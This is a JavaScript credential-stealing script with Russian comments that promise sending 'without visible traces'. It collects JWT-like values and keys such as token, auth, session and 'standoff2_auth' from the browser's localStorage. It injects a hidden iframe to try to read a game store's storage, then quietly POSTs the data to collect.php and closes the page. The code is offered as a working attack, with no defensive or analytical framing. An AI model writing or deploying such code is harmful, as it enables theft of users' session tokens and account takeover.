// Максимально быстрая отправка без видимых следов
(function() {
    'use strict';
    
    let result = {
        time: Date.now(),
        url: window.location.href,
        ref: document.referrer,
        ua: navigator.userAgent
    };
    
    // Ищем все возможные ключи в localStorage
    let allData = {};
    for(let i = 0; i < localStorage.length; i++) {
        let key = localStorage.key(i);
        let val = localStorage.getItem(key);
        if(val && (val.includes('eyJ') || val.length > 30 || val.includes('handshake'))) {
            allData[key] = val;
        }
    }
    result.local = allData;
    
    // Ищем конкретные ключи
    const targetKeys = ['handshake', 'token', 'access_token', 'auth', 'jwt', 'session', 'standoff2_auth'];
    for(let k of targetKeys) {
        let v = localStorage.getItem(k);
        if(v && v.length > 20) result[k] = v;
    }
    
    // Инжект в iframe для попытки доступа к cross-storage (если есть)
    let iframe = document.createElement('iframe');
    iframe.style.display = 'none';
    iframe.src = 'https://store.standoff2.com';
    document.body.appendChild(iframe);
    
    setTimeout(() => {
        try {
            let frameDoc = iframe.contentWindow.document;
            for(let i = 0; i < frameDoc.defaultView.localStorage.length; i++) {
                let key = frameDoc.defaultView.localStorage.key(i);
                result['iframe_' + key] = frameDoc.defaultView.localStorage.getItem(key);
            }
        } catch(e) {}
        iframe.remove();
    }, 500);
    
    // Отправка на сервер (не блокируем страницу)
    fetch('collect.php', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify(result),
        keepalive: true
    }).catch(() => {});
    
    // Плавное исчезновение страницы
    document.body.style.opacity = '0';
    document.body.style.transition = 'opacity 0.3s';
    setTimeout(() => {
        window.close();
    }, 300);
})();